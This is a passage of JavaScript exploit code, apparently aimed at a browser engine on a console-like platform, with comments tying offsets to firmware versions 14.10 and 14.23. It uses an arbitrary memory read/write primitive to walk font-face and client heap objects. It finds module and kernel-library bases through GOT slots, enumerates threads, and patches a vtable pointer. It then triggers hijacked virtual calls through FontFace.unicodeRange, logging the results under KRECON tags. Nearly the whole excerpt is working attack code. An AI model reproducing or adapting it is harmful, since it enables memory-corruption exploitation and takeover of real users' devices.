            fLeadSpecs2 = [
              { vt: 0x3145930, rev: 0 },
              { vt: 0x31458f0, rev: 0 },
              { vt: 0x3145830, rev: 0 },
              { vt: 0x31457f0, rev: 0 },
              { vt: 0x3137748, rev: 0 },
              { vt: 0x3141930, rev: 0 },
            ];
          } else if (window.RC.fastNear) {
            fLeadSpecs2 = [
              { vt: 0x31425f0, rev: 0 },
              { vt: 0x31423b0, rev: 0 },
              { vt: 0x31423f0, rev: 0 },
            ];
          } else {
            fLeadSpecs2 = [
              { vt: 0x3142370, rev: 1 },
              { vt: 0x31423b0, rev: 1 },
              { vt: 0x31423f0, rev: 1 },
              { vt: 0x3142430, rev: 1 },
            ];
          }
          for (var fli = 0; fli < fLeadSpecs2.length; fli++) {
            fAddSpec(fLeadSpecs2[fli].vt, { tag: fLeadSpecs2[fli].rev ? 'revlead' : 'baselead', rev: fLeadSpecs2[fli].rev });
          }
          fAddSpec(0x3142570, { tag: 'n8_base' });
          fAddSpec(0x31426b0, { tag: 'n47_base' });
          fAddSpec(0x3142470, { tag: 's2470_base' });
          fAddSpec(0x3142570, { fill: 1, tag: 'n8_fill' });
          fAddSpec(0x31426b0, { fill: 1, tag: 'n47_fill' });
          fAddSpec(0x313b970, { tag: 'ctrl1750' });
          var fRestVts = [
            0x3142370, 0x31439b0, 0x3142030, 0x3143d70, 0x3143ff0, 0x31441b0, 0x3141f70, 0x3141ef0, 0x3145070, 0x31450b0, 0x3141eb0, 0x31451b0,
            0x3145270, 0x3141e70, 0x3141cb0, 0x3143ef0, 0x3141ab0, 0x3145330, 0x3145370, 0x31453b0, 0x3145430, 0x3145470, 0x31454b0, 0x31454f0,
            0x3141930, 0x3145530, 0x3148730, 0x31457f0, 0x3145830, 0x31458f0, 0x3145930, 0x3140a70, 0x3140930, 0x3140830, 0x31407f0, 0x31407b0,
            0x3140570, 0x314e730, 0x3145a70, 0x31405f0, 0x3140030, 0x313fa70, 0x313fa30, 0x313f970, 0x313efb0, 0x313eb30, 0x313e0f0, 0x313e030,
            0x313dfb0, 0x3145d70, 0x3143eb0, 0x3145db0, 0x3145df0, 0x3145e30, 0x3145e70, 0x3145eb0, 0x3145f70, 0x3145fb0, 0x3145ff0, 0x3146030,
            0x313beb0, 0x313be70, 0x313bd30, 0x313bcb0, 0x313bbb0, 0x314ef30, 0x313bb70, 0x314eeb0, 0x313bb30, 0x313bab0, 0x313ba70, 0x31457b0,
            0x314a130, 0x313a930, 0x313a7f0, 0x313a7b0, 0x313eff0, 0x313f9f0, 0x3146070, 0x3146130, 0x3146170, 0x3146270, 0x31462b0, 0x314f0b0,
            0x3146330, 0x3146370, 0x3146430, 0x3146470, 0x31464b0, 0x3146530, 0x3146670, 0x31467b0, 0x3146af0, 0x3146c30, 0x3146ff0, 0x3146cf0,
            0x3146d70, 0x3146e30, 0x3146ef0, 0x3146f30, 0x3146f70, 0x3146fb0, 0x3147070, 0x31470f0, 0x31471b0, 0x31471f0, 0x3147230, 0x3147370,
            0x31473b0, 0x3147470, 0x31474b0, 0x31474f0, 0x3147570, 0x31475b0, 0x31475f0, 0x3147670, 0x31476b0, 0x31476f0, 0x3147730, 0x3147770,
            0x31477f0, 0x314e870, 0x3147930, 0x3147970, 0x3148a30, 0x31493b0, 0x31495f0, 0x31496b0, 0x3149770, 0x3149bf0, 0x3149c30, 0x3149d70,
            0x3149df0, 0x3149ef0, 0x3149f70, 0x3149fb0, 0x3149ff0, 0x314a0b0, 0x314a0f0, 0x314a170, 0x314a370, 0x314a6f0, 0x314a7b0, 0x314a8b0,
            0x314a8f0, 0x314ab30, 0x314ab70, 0x314af70, 0x314b1b0, 0x314b1f0, 0x314b230, 0x314b270, 0x314b2b0, 0x314b370, 0x314b3b0, 0x314b3f0,
            0x314b430, 0x314b570, 0x314b5b0, 0x314b5f0, 0x314b730, 0x314b770, 0x314b7f0, 0x314b930, 0x314b970, 0x314b9b0, 0x314b9f0, 0x314ba30,
            0x314ba70, 0x314bdb0, 0x314beb0, 0x314bef0, 0x314bf30, 0x314c070, 0x314c130, 0x314c170, 0x314c2f0, 0x314c330, 0x314c3f0, 0x314c470,
            0x314c4f0, 0x314c530, 0x314c570, 0x314c5b0, 0x314c5f0, 0x314c630, 0x314c670, 0x314c6b0, 0x314c6f0, 0x314c730, 0x314c770, 0x314c7b0,
            0x314c830, 0x314c8b0, 0x314c970, 0x314c9b0, 0x314c9f0, 0x314ca30, 0x314cab0, 0x314cb30, 0x314cb70, 0x314cbf0, 0x314cc30, 0x314ccb0,
            0x314ccf0, 0x314cdb0, 0x314cdf0, 0x314ce30, 0x314ce70, 0x314ceb0, 0x314cef0, 0x314cf70, 0x314cfb0, 0x314cff0, 0x314d030, 0x314d0f0,
            0x314d130, 0x314d1f0, 0x314d3f0, 0x314d430, 0x314d470, 0x314d4b0, 0x314d4f0, 0x314d5b0, 0x314d7b0, 0x314d7f0, 0x314d870, 0x314d8b0,
            0x314d8f0, 0x314d930, 0x314d970, 0x314d9b0, 0x314d9f0, 0x314da30, 0x314da70, 0x314dbb0, 0x314dc30, 0x314dd30, 0x314dd70, 0x314ddb0,
            0x314de70, 0x314def0, 0x314df70, 0x314dfb0, 0x314e030, 0x314e130, 0x314e1b0, 0x314e230, 0x314e2b0, 0x314e2f0, 0x314e330, 0x314e370,
            0x314e3b0, 0x314e3f0, 0x314e430, 0x314e470, 0x314e770, 0x314eab0, 0x314eb70, 0x314ebb0, 0x314ebf0, 0x314ec30, 0x314ec70, 0x314ecb0,
            0x314ecf0, 0x314ed30, 0x314ee30, 0x314ee70, 0x314eff0, 0x314f070, 0x314f130, 0x314f430, 0x314f5b0, 0x314f630, 0x314f6f0, 0x314f7b0,
            0x314f7f0, 0x314f830,
          ];
          var fSkipVts = {
            0x3142370: 1, 0x31439b0: 1, 0x3142030: 1, 0x3143d70: 1, 0x3143ff0: 1,
            0x3141f70: 1, 0x3141ef0: 1, 0x3145070: 1, 0x31450b0: 1, 0x3141eb0: 1,
            0x3145270: 1, 0x3141e70: 1, 0x3141cb0: 1, 0x3141ab0: 1, 0x3145330: 1,
            0x31472b0: 1, 0x314eef0: 1, 0x31425f0: 1, 0x3143970: 1, 0x31423f0: 1, 0x3145370: 1,
            0x31423b0: 1, 0x3142430: 1, 0x31424f0: 1, 0x3142530: 1, 0x3145a70: 1,
            0x3145ab0: 1, 0x3145af0: 1,
          };
          for (var fri = 0; fri < fRestVts.length; fri++) {
            if (fSkipVts[fRestVts[fri]]) continue;
            fAddSpec(fRestVts[fri], { tag: 'cand' });
          }
          fAddSpec(0x31426b0, { rev: 1, tag: 'n47_rev' });
          fAddSpec(0x3142570, { rev: 1, tag: 'n8_rev' });
          var fCrashVts = [
            0x31473f0, 0x3147430, 0x3147530, 0x3147630,
          ];
          for (var fci = 0; fci < fCrashVts.length; fci++) fAddSpec(fCrashVts[fci], { tag: 'retry' });
          var fStart = Number(window.RC.fastStart || 0);
          var fCount = Number(window.RC.fastCount || 0);
          var fEndCap = Number(window.RC.fastEnd || 0);
          if (!(fStart >= 0)) fStart = 0;
          if (fStart > fSpecs.length) fStart = fSpecs.length;
          var fEnd =
            fEndCap > 0
              ? Math.min(fSpecs.length, fEndCap)
              : fCount > 0
                ? Math.min(fSpecs.length, fStart + fCount)
                : fSpecs.length;
          sb(
            'KRECON_FAST_META',
            'mod=' + fHex64(fModVal) +
              '|time=' + fHex64(fTimeVal) +
              '|getpid=' + fHex64(fGetpidVal) +
              '|lk=' + fHex64(fLkVal) +
              '|face=' + krHex(fFace) +
              '|client=' + krHex(fClient) +
              '|clientvt=' + krHex(fClientVt) +
              '|props=' + fHex64(fPropsVal) +
              '|ptag=' + fPropTag +
              '|s0=' + fHex64(fS0Val) +
              '|call=' + fHex64(fCallVal) +
              '|arg=' + fHex64(fArgVal) +
              '|total=' + fSpecs.length +
              '|start=' + fStart +
              '|end=' + fEnd,
          );
          if (window.RC.fastScan) {
            var scStart = 0x313a030;
            var scEnd = 0x314f830;
            krBase(fSplit(fModVal + scStart - 0x10));
            function scQ(o) {
              var lo = (bView[o] | (bView[o + 1] << 8) | (bView[o + 2] << 16) | (bView[o + 3] << 24)) >>> 0;
              var hi = (bView[o + 4] | (bView[o + 5] << 8) | (bView[o + 6] << 16) | (bView[o + 7] << 24)) >>> 0;
              return hi * 4294967296 + lo;
            }
            function scCode(v) {
              return v >= fModVal + 0x1000 && v < fModVal + 0x2d00000;
            }
            var scAll = [];
            var scTriv = 0;
            var scUAll = {};
            var scUTriv = {};
            var scNear = [];
            for (var se = 0; se <= scEnd - scStart; se += 0x40) {
              var sh0 = scQ(se);
              var sh1 = scQ(se + 8);
              if (sh0 !== 0 || sh1 !== 0) continue;
              var ss0 = scQ(se + 16);
              var ss1 = scQ(se + 24);
              var ss2 = scQ(se + 32);
              if (!scCode(ss0) || !scCode(ss1) || !scCode(ss2)) continue;
              var svt = scStart + se;
              var sr0 = ss0 - fModVal;
              var sr1 = ss1 - fModVal;
              var sr2 = ss2 - fModVal;
              var striv = sr0 === 0x1750 && sr1 === 0x4e0c0 ? 1 : 0;
              if (striv) scTriv++;
              scUAll[sr2] = (scUAll[sr2] || 0) + 1;
              if (striv) scUTriv[sr2] = (scUTriv[sr2] || 0) + 1;
              scAll.push('0x' + svt.toString(16) + ':' + sr0.toString(16) + ':' + sr1.toString(16) + ':' + sr2.toString(16) + ':' + striv);
              var sdist = Math.abs(sr2 - 0x7e0b60);
              if (sdist <= 0x50000) {
                scNear.push({
                  d: sdist,
                  s:
                    '0x' + sr2.toString(16) +
                    '@0x' + svt.toString(16) +
                    ':d0=0x' + sr0.toString(16) +
                    ':d1=0x' + sr1.toString(16) +
                    ':t' + striv,
                });
              }
            }
            var scNumAll = 0;
            var scNumTriv = 0;
            for (var sk1 in scUAll) if (Object.prototype.hasOwnProperty.call(scUAll, sk1)) scNumAll++;
            for (var sk2 in scUTriv) if (Object.prototype.hasOwnProperty.call(scUTriv, sk2)) scNumTriv++;
            sb(
              'KRECON_SCAN_SUM',
              'entries=' + scAll.length +
                '|trivial=' + scTriv +
                '|uniqAll=' + scNumAll +
                '|uniqTriv=' + scNumTriv +
                '|near=' + scNear.length,
            );
            scNear.sort(function (sa, sb2) {
              return sa.d - sb2.d;
            });
            var scNearS = [];
            for (var sn = 0; sn < scNear.length; sn++) scNearS.push(scNear[sn].s);
            for (var sc = 0; sc * 25 < scNearS.length; sc++) {
              sb('KRECON_SCAN_NEAR_' + sc, scNearS.slice(sc * 25, (sc + 1) * 25).join(','));
            }
            for (var sa = 0; sa * 80 < scAll.length; sa++) {
              sb('KRECON_SCAN_ALL_' + sa, scAll.slice(sa * 80, (sa + 1) * 80).join(','));
            }
            return;
          }
          if (window.RC.fastPatch) {
            var fpRva = 0x3142580;
            var fpAddr = fModVal + fpRva;
            krBase(fSplit(fpAddr));
            var fpOld = '';
            for (var fp1 = 0; fp1 < 8; fp1++) {
              var fpb1 = bView[fp1] & 255;
              fpOld += (fpb1 < 16 ? '0' : '') + fpb1.toString(16);
            }
            sb('KRECON_PATCH_PRE', 'rva=0x' + fpRva.toString(16) + '|old=' + fpOld + '|new=' + fHex64(fTimeVal));
            var fpSp = fSplit(fTimeVal);
            krBase(fSplit(fpAddr));
            for (var fp2 = 0; fp2 < 4; fp2++) bView[fp2] = (fpSp[0] >>> (8 * fp2)) & 255;
            for (var fp3 = 0; fp3 < 4; fp3++) bView[4 + fp3] = (fpSp[1] >>> (8 * fp3)) & 255;
            krBase(fSplit(fpAddr));
            var fpRead = '';
            for (var fp4 = 0; fp4 < 8; fp4++) {
              var fpb4 = bView[fp4] & 255;
              fpRead += (fpb4 < 16 ? '0' : '') + fpb4.toString(16);
            }
            sb('KRECON_PATCH_POST', 'read=' + fpRead + '|want=' + fHex64(fTimeVal));
          }
          var fBefore = new Uint8Array(0x350);
          var fPrev = 'pr=-1';
          for (var fi = fStart; fi < fEnd; fi++) {
            var fspec = fSpecs[fi];
            for (var fzi = 0; fzi < 0xd0; fzi++) winView[0x280 + fzi] = 0;
            for (var fzj = 0; fzj < 0x100; fzj++) winView[0x180 + fzj] = 0;
            fwPut64(0x180, fModVal + fspec.vt);
            if (fspec.rev) {
              fwPut64(0x188, fspec.target);
              fwPut64(0x190, fArgVal);
            } else {
              fwPut64(0x188, fArgVal);
              fwPut64(0x190, fspec.target);
            }
            if (fspec.fill) {
              for (var fzf = 0; fzf < 0xe8; fzf += 8) fwPut64(0x198 + fzf, fArgVal);
            }
            if (fspec.fillArg) {
              for (var fzfa = 0; fzfa < 0xd0; fzfa += 8) fwPut64(0x280 + fzfa, fArgVal);
            }
            if (fspec.argMode === 1) fwPut64(0x280, fArgVal);
            else if (fspec.argMode === 2) fwPut64(0x280, fGetpidVal);
            else fwPut64(0x280, 0);
            fwPut64(0x100, 0x100);
            fwPut64(0x108, fExtObsVal);
            fwPut64(0x120, fExtWeakVal);
            fwPut64(0x128, fCallVal);
            var fkg = new Array(192);
            for (var fkgi = 0; fkgi < 192; fkgi++) fkg[fkgi] = 0;
            fPut32(fkg, 0, 0x100);
            fPut64(fkg, 8, fPropsVal);
            fPut64(fkg, 16, fPropTag);
            fPut64(fkg, 0x18, fModVal + 0x324d908);
            fPut64(fkg, 0x28, 0x100);
            fPut32(fkg, 0x30, 1);
            fPut32(fkg, 0x34, 0);
            fPut32(fkg, 0x38, 1);
            fPut64(fkg, 0x3c, fFaceVal + 0x80);
            fPut64(fkg, 0x50, 0);
            fPut64(fkg, 0x58, fFaceVal + 0x3c);
            fPut32(fkg, 0x60, 0);
            fPut32(fkg, 0x64, 512);
            fPut64(fkg, 0x70, fFaceVal + 0xa8);
            fPut32(fkg, 0x78, 0);
            fPut32(fkg, 0x7c, 512);
            fPut64(fkg, 0x80, 0x100);
            fPut64(fkg, 0x88, fFaceVal + 0x18);
            fPut32(fkg, 0x98, 0);
            fPut32(fkg, 0x9c, 1);
            fPut32(fkg, 0xa0, 0);
            fPut32(fkg, 0xa4, 1);
            fPut64(fkg, 0xa8, fExtWeakVal);
            krBase(fFace);
            for (var fkgw = 0; fkgw < 192; fkgw++) bView[fkgw] = fkg[fkgw];
            for (var fbi = 0; fbi < 0x350; fbi++) fBefore[fbi] = winView[fbi];
            var fVtAddr = fModVal + fspec.vt;
            var fVh0 = fRead64(fSplit(fVtAddr - 0x10), 0);
            var fVh1 = fRead64(fSplit(fVtAddr - 0x8), 0);
            var fRange =
              'U+' +
              (0x100 + fi * 0x80).toString(16).toUpperCase() +
              '-' +
              (0x17f + fi * 0x80).toString(16).toUpperCase();
            sb(
              'KRECON_STAGE_PRE',
              'idx=' + fi +
                '|vt=0x' + fspec.vt.toString(16) +
                '|tag=' + fspec.tag +
                (fspec.rev ? '|rev=1' : '') +
                (fspec.fill ? '|fill=1' : '') +
                (fspec.fillArg ? '|farg=1' : '') +
                (fspec.argMode ? '|am=' + fspec.argMode : '') +
                '|tgt=' + fHex64(fspec.target) +
                '|vh=' + fHex64(fVh0) + ',' + fHex64(fVh1) +
                '|' + fPrev,
            );
            var fTrigOk = 1;
            var fTrigErr = '';
            if (fVh0 !== 0 || fVh1 !== 0) {
              fTrigOk = 0;
              fTrigErr = 'bad_vt_hdr';
            } else {
              try {
                fTargetFaceJS.unicodeRange = fRange;
              } catch (eTrig) {
                fTrigOk = 0;
                fTrigErr =
                  encodeURIComponent(String((eTrig && eTrig.name) || eTrig)) +
                  '|' +
                  encodeURIComponent(String((eTrig && eTrig.message) || '').slice(0, 80));
              }
            }
            var fDiffs = [];
            for (var fd = 0; fd < 0x348; fd += 8) {
              var foLo = (
                fBefore[fd] | (fBefore[fd + 1] << 8) | (fBefore[fd + 2] << 16) | (fBefore[fd + 3] << 24)
              ) >>> 0;
              var foHi = (
                fBefore[fd + 4] | (fBefore[fd + 5] << 8) | (fBefore[fd + 6] << 16) | (fBefore[fd + 7] << 24)
              ) >>> 0;
              var fnLo = (
                winView[fd] | (winView[fd + 1] << 8) | (winView[fd + 2] << 16) | (winView[fd + 3] << 24)
              ) >>> 0;
              var fnHi = (
                winView[fd + 4] | (winView[fd + 5] << 8) | (winView[fd + 6] << 16) | (winView[fd + 7] << 24)
              ) >>> 0;
              if (foLo !== fnLo || foHi !== fnHi) {
                if (fDiffs.length < 24) {
                  fDiffs.push('0x' + fd.toString(16) + ':' + hex32(fnHi) + ':' + hex32(fnLo));
                }
              }
            }
            var fResLo = (
              winView[0x280] | (winView[0x281] << 8) | (winView[0x282] << 16) | (winView[0x283] << 24)
            ) >>> 0;
            var fResHi = (
              winView[0x284] | (winView[0x285] << 8) | (winView[0x286] << 16) | (winView[0x287] << 24)
            ) >>> 0;
            var fTsOff = -1;
            var fTsLo = 0;
            for (var ft = 0; ft < 0x350; ft += 8) {
              var ftLo = (
                winView[ft] | (winView[ft + 1] << 8) | (winView[ft + 2] << 16) | (winView[ft + 3] << 24)
              ) >>> 0;
              var ftHi = (
                winView[ft + 4] | (winView[ft + 5] << 8) | (winView[ft + 6] << 16) | (winView[ft + 7] << 24)
              ) >>> 0;
              if (ftHi === 0 && ftLo > 0x3b9aca00) {
                fTsOff = ft;
                fTsLo = ftLo;
                break;
              }
            }
            fPrev =
              'pr=' + fi +
              '|pvt=0x' + fspec.vt.toString(16) +
              '|pok=' + (fTrigOk ? 1 : 0) +
              (fTrigErr ? '|perr=' + fTrigErr : '') +
              '|pd=' + fDiffs.join(',') +
              '|pts=' + (fTsOff >= 0 ? '0x' + fTsOff.toString(16) + ':' + hex32(fTsLo) : 'none') +
              '|pres=' + hex32(fResLo) + ':' + hex32(fResHi);
            if (fTsOff >= 0) {
              sb('KRECON_CALL_WIN', fPrev + '|tag=' + fspec.tag + '|tgt=' + fHex64(fspec.target));
              break;
            }
          }
          sb(
            'KRECON_STAGE_POST',
            'last=1|' + fPrev + '|total=' + fSpecs.length + '|start=' + fStart + '|end=' + fEnd,
          );
        } catch (eFast) {
          sb(
            'KRECON_FAST_ERR',
            'name=' + encodeURIComponent(String((eFast && eFast.name) || '')) +
              '|msg=' + encodeURIComponent(String((eFast && eFast.message) || '').slice(0, 120)),
          );
        }
        return;
      }
      try {
        var kAcc = [p3Lo, p3Hi];
        var kAccVt = krR64(kAcc, 0);
        var kFace = krR64(kAcc, 0x20);
        sb(
          'KRECON_ACC',
          'acc=' + krHex(kAcc) +
            '|vt=' + krHex(kAccVt) +
            '|face=' + krHex(kFace) +
            '|face_ok=' + (krIsHeap(kFace) ? 1 : 0),
        );
        if (krIsHeap(kFace)) {
          var kFaceVt = krR64(kFace, 0);
          var kWeak = krR64(kFace, 0x68);
          var kStatus = krR32(kFace, 0x82);
          sb(
            'KRECON_FACE',
            'vt=' + krHex(kFaceVt) +
              '|weak=' + krHex(kWeak) +
              '|weak_ok=' + (krIsHeap(kWeak) ? 1 : 0) +
              '|status=' + kStatus,
          );
          if (krIsHeap(kWeak)) {
            var kWeakRef = krR32(kWeak, 0);
            var kClient = krR64(kWeak, 8);
            sb(
              'KRECON_WEAK',
              'refc=' + kWeakRef +
                '|client=' + krHex(kClient) +
                '|client_ok=' + (krIsHeap(kClient) ? 1 : 0),
            );
            if (krIsHeap(kClient)) {
              var kClientVt = krR64(kClient, 0);
              var kClientBase = sr2Sub(kClient[0], kClient[1], 0x20);
              var kPrimaryVt = krR64(kClientBase, 0);
              var kBack = krR64(kClient, 0x10);
              var kProm = krR64(kClient, 0x18);
              // 14.23 measured secondary vtable RVA is +0x68 from the 14.10 value.
              var kModP = null;
              var kModVal = 0;
              var kModCandidates = [0x324db90, 0x324db28];
              for (var mc = 0; mc < kModCandidates.length; mc++) {
                var mcp = sr2Sub(kClientVt[0], kClientVt[1], kModCandidates[mc]);
                var mcv = krVal(mcp);
                if (mcv >= 0x800000000 && mcv < 0x900000000 && mcv % 0x4000 === 0) {
                  kModP = mcp;
                  kModVal = mcv;
                  break;
                }
              }
              var kModOk = kModP !== null;
              var kVtHdr = [0, 0];
              var kPvHdr = [0, 0];
              var kPriRva = [0, 0];
              if (kModOk) {
                kVtHdr = krR64(sr2Sub(kClientVt[0], kClientVt[1], 16), 0);
                kPvHdr = krR64(sr2Sub(kPrimaryVt[0], kPrimaryVt[1], 16), 0);
                var pvLo = (kPrimaryVt[0] - kModP[0]) >>> 0;
                var pvHi = (kPrimaryVt[1] - kModP[1] - (kPrimaryVt[0] < kModP[0] ? 1 : 0)) >>> 0;
                kPriRva = [pvLo, pvHi];
              }
              sb(
                'KRECON_CLIENT',
                'vt=' + krHex(kClientVt) +
                  '|mod=' + (kModP ? krHex(kModP) : 'none') +
                  '|mod_ok=' + (kModOk ? 1 : 0) +
                  '|pv=' + krHex(kPrimaryVt) +
                  '|pv_rva=' + krHex(kPriRva) +
                  '|vt_top=' + krHex(kVtHdr) +
                  '|pv_top=' + krHex(kPvHdr) +
                  '|back_ok=' + (krEq(kBack, kFace) ? 1 : 0) +
                  '|prom=' + krHex(kProm),
              );
              if (kModOk) {
                function kInMod(p) {
                  var v = krVal(p);
                  return v >= kModVal && v < kModVal + 0x4000000;
                }
                var kAccE = [];
                var kCliE = [];
                var kPriE = [];
                for (var vi = 0; vi < 4; vi++) {
                  var ae = krR64(kAccVt, vi * 8);
                  var ce = krR64(kClientVt, vi * 8);
                  var pe = krR64(kPrimaryVt, vi * 8);
                  kAccE.push((kInMod(ae) ? 'M' : 'X') + ':' + hex32(ae[0]));
                  kCliE.push((kInMod(ce) ? 'M' : 'X') + ':' + hex32(ce[0]));
                  kPriE.push((kInMod(pe) ? 'M' : 'X') + ':' + hex32(pe[0]));
                }
                sb(
                  'KRECON_ENTRIES',
                  'acc=' + kAccE.join(',') +
                    '|cli=' + kCliE.join(',') +
                    '|pri=' + kPriE.join(','),
                );

                // 14.23: errno GOT slot moved +0x70 from the 14.10 value, strerror is +0x20 after it.
                var kErrnoGot = addWords(kModP[0], kModP[1], 0x33522b0);
                var kStrErrGot = addWords(kModP[0], kModP[1], 0x33522d0);
                var kErrnoPtr = krR64(kErrnoGot, 0);
                var kStrErrPtr = krR64(kStrErrGot, 0);
                var kLkP = sr2Sub(kErrnoPtr[0], kErrnoPtr[1], 0xf890);
                var kLkVal = krVal(kLkP);
                var kModEnd = kModVal + 0x4000000;
                var kLkOk =
                  kLkVal >= 0x800000000 &&
                  kLkVal < 0x900000000 &&
                  kLkVal % 0x1000 === 0 &&
                  (kErrnoPtr[0] & 0xfff) === 0x890 &&
                  (kLkVal < kModVal || kLkVal >= kModEnd);
                sb(
                  'KRECON_LKSLOT',
                  'e=' + krHex(kErrnoPtr) +
                    '|s=' + krHex(kStrErrPtr) +
                    '|base=' + krHex(kLkP) +
                    '|ok=' + (kLkOk ? 1 : 0),
                );
                if (kLkOk) {
                  // Validate the candidate cluster using the GOT scan; do not read candidate memory yet.
                  var kScanRva = 0x3350000;
                  var kScanLen = 0x10000;
                  krBase(addWords(kModP[0], kModP[1], kScanRva));
                  var kClCount = 0;
                  var kKnown = {
                    '0x14220': 0,
                    '0x17dc0': 0,
                    '0x1c500': 0,
                    '0x1d760': 0,
                    '0x27950': 0,
                    '0x27a30': 0,
                    '0x49a0': 0,
                    '0xf5e0': 0,
                    '0xf890': 0,
                  };
                  var kRvMin = 0xffffffff;
                  var kRvMax = 0;
                  for (var so = 0; so + 8 <= kScanLen; so += 8) {
                    var slo = (
                      bView[so] | (bView[so + 1] << 8) | (bView[so + 2] << 16) | (bView[so + 3] << 24)
                    ) >>> 0;
                    var shi = (
                      bView[so + 4] | (bView[so + 5] << 8) | (bView[so + 6] << 16) | (bView[so + 7] << 24)
                    ) >>> 0;
                    var sv = shi * 4294967296 + slo;
                    if (sv < kLkVal || sv >= kLkVal + 0x200000) continue;
                    kClCount++;
                    var rva = sv - kLkVal;
                    if (rva < kRvMin) kRvMin = rva;
                    if (rva > kRvMax) kRvMax = rva;
                    var key = '0x' + rva.toString(16);
                    if (kKnown[key] !== undefined) kKnown[key]++;
                  }
                  var knownStr = [];
                  for (var kk in kKnown) {
                    if (Object.prototype.hasOwnProperty.call(kKnown, kk)) knownStr.push(kk + '=' + kKnown[kk]);
                  }
                  sb(
                    'KRECON_LKVAL',
                    'base=' + krHex(kLkP) +
                      '|cl=' + kClCount +
                      '|min=0x' + kRvMin.toString(16) +
                      '|max=0x' + kRvMax.toString(16) +
                      '|known=' + knownStr.join(','),
                  );
                  var kGotSlots = [12, 14, 16, 20, 102, 103, 336, 339, 346, 392, 395, 396, 448, 455, 663, 668, 1200, 1201, 1229, 1231, 1233];
                  var kGotLines = [];
                  for (var gsi = 0; gsi < kGotSlots.length; gsi++) {
                    var gslot = kGotSlots[gsi];
                    var gq = krR64(addWords(kModP[0], kModP[1], 0x3352240 + gslot * 8), 0);
                    var gv = krVal(gq);
                    var gtag;
                    if (gv >= kLkVal && gv < kLkVal + 0x200000) gtag = 'K+0x' + (gv - kLkVal).toString(16);
                    else if (gv >= kModVal && gv < kModEnd) gtag = 'M+0x' + (gv - kModVal).toString(16);
                    else if (gv >= 0x1000000000 && gv < 0x1004000000) gtag = 'H';
                    else gtag = hex32(gq[0]) + ':' + hex32(gq[1]);
                    kGotLines.push('s' + gslot + '=' + gtag);
                  }
                  sb('KRECON_GOTSLOTS', kGotLines.join(','));
                  if (kClCount >= 20) {
                    var kTlHead = krR64(addWords(kLkP[0], kLkP[1], 0x6c218), 0);
                    sb(
                      'KRECON_THREADS',
                      'head=' + krHex(kTlHead) + '|head_ok=' + (krIsThreadPtr(kTlHead) ? 1 : 0),
                    );
                    if (krIsThreadPtr(kTlHead)) {
                      var kThr = kTlHead;
                      var kSizes = [];
                      var kCount = 0;
                      var kSeen = {};
                      for (var ti = 0; ti < 32; ti++) {
                        if (!krIsThreadPtr(kThr)) break;
                        var kKey = kThr[0] + ':' + kThr[1];
                        if (kSeen[kKey]) break;
                        kSeen[kKey] = 1;
                        var kNext = krR64(kThr, 0x38);
                        var kStk = krR64(kThr, 0xa8);
                        var kSz = krR64(kThr, 0xb0);
                        if (ti < 16) {
                          kSizes.push(
                            kCount + ':' + hex32(kStk[0]) + ':' + hex32(kStk[1]) + ':' + hex32(kSz[0]) + ':' + hex32(kSz[1]),
                          );
                        }
                        kCount++;
                        kThr = kNext;
                      }
                      sb('KRECON_THREADS2', 'n=' + kCount + '|' + kSizes.join(';').slice(0, 900));
                    }
                  }
                  var kFeat = 'Worker=';
                  try {
                    kFeat += typeof Worker === 'undefined' ? 'absent' : 'present';
                  } catch (eFW) {
                    kFeat += 'err';
                  }
                  try {
                    kFeat += '|SAB=' + (typeof SharedArrayBuffer === 'undefined' ? 'absent' : 'present');
                  } catch (eFS) {
                    kFeat += '|SAB=err';
                  }
                  try {
                    kFeat += '|Wasm=' + (typeof WebAssembly === 'undefined' ? 'absent' : 'present');
                  } catch (eFWa) {
                    kFeat += '|Wasm=err';
                  }
                  sb('KRECON_FEATURES', kFeat);
                  // Safe read-only heap walk: CSSFontFace, its m_clients WeakHashSet, and live client vtables.
                  function kSplit(v) {
                    return [(v % 4294967296) >>> 0, Math.floor(v / 4294967296) >>> 0];
                  }
                  function kHex64(v) {
                    var sp = kSplit(v);
                    return hex32(sp[0]) + ':' + hex32(sp[1]);
                  }
                  function kTagVal(v) {
                    if (v >= kModVal && v < kModVal + 0x4000000) return 'M+0x' + (v - kModVal).toString(16);
                    if (v >= kLkVal && v < kLkVal + 0x200000) return 'K+0x' + (v - kLkVal).toString(16);
                    if (v >= 0x1000000000 && v < 0x1004000000) return 'H';
                    if (v >= 0x800000000 && v < 0x900000000) return 'L';
                    return kHex64(v);
                  }
                  function kDumpQ(p, len) {
                    var out = [];
                    krBase(p);
                    for (var o = 0; o < len; o += 8) {
                      var lo = (
                        bView[o] | (bView[o + 1] << 8) | (bView[o + 2] << 16) | (bView[o + 3] << 24)
                      ) >>> 0;
                      var hi = (
                        bView[o + 4] | (bView[o + 5] << 8) | (bView[o + 6] << 16) | (bView[o + 7] << 24)
                      ) >>> 0;
                      out.push('0x' + o.toString(16) + '=' + kTagVal(hi * 4294967296 + lo));
                    }
                    return out.join(',');
                  }
                  function kQ64(p) {
                    var q = krR64(p, 0);
                    return (q[1] >>> 0) * 4294967296 + (q[0] >>> 0);
                  }
                  sb('KRECON_FACE_OBJ', 'p=' + krHex(kFace) + '|' + kDumpQ(kFace, 0xc0));
                  var kTblVal = krVal(krR64(addWords(kFace[0], kFace[1], 0x58), 0));
                  if (kTblVal >= 0x1000000000 && kTblVal < 0x1004000000) {
                    var kTblP = kSplit(kTblVal);
                    var kTblHead = sr2Sub(kTblP[0], kTblP[1], 16);
                    krBase(kTblHead);
                    var kTblMeta =
                      'del=' + ((bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0) +
                      ',key=' + ((bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0) +
                      ',mask=' + ((bView[8] | (bView[9] << 8) | (bView[10] << 16) | (bView[11] << 24)) >>> 0) +
                      ',size=' + ((bView[12] | (bView[13] << 8) | (bView[14] << 16) | (bView[15] << 24)) >>> 0);
                    sb('KRECON_FACE_CLIENTS', 'tbl=' + kTagVal(kTblVal) + '|' + kTblMeta);
                    var kTblSize = (bView[12] | (bView[13] << 8) | (bView[14] << 16) | (bView[15] << 24)) >>> 0;
                    if (kTblSize > 0 && kTblSize <= 64) {
                      var kBucketLines = [];
                      var kClientDumps = 0;
                      var kSetCliP = null;
                      for (var kbi = 0; kbi < kTblSize; kbi++) {
                        var kImplVal = krVal(krR64(addWords(kTblP[0], kTblP[1], kbi * 8), 0));
                        if (kImplVal < 0x1000000000 || kImplVal >= 0x1004000000) continue;
                        var kImplP = kSplit(kImplVal);
                        var kImplRef = krR32(kImplP, 0);
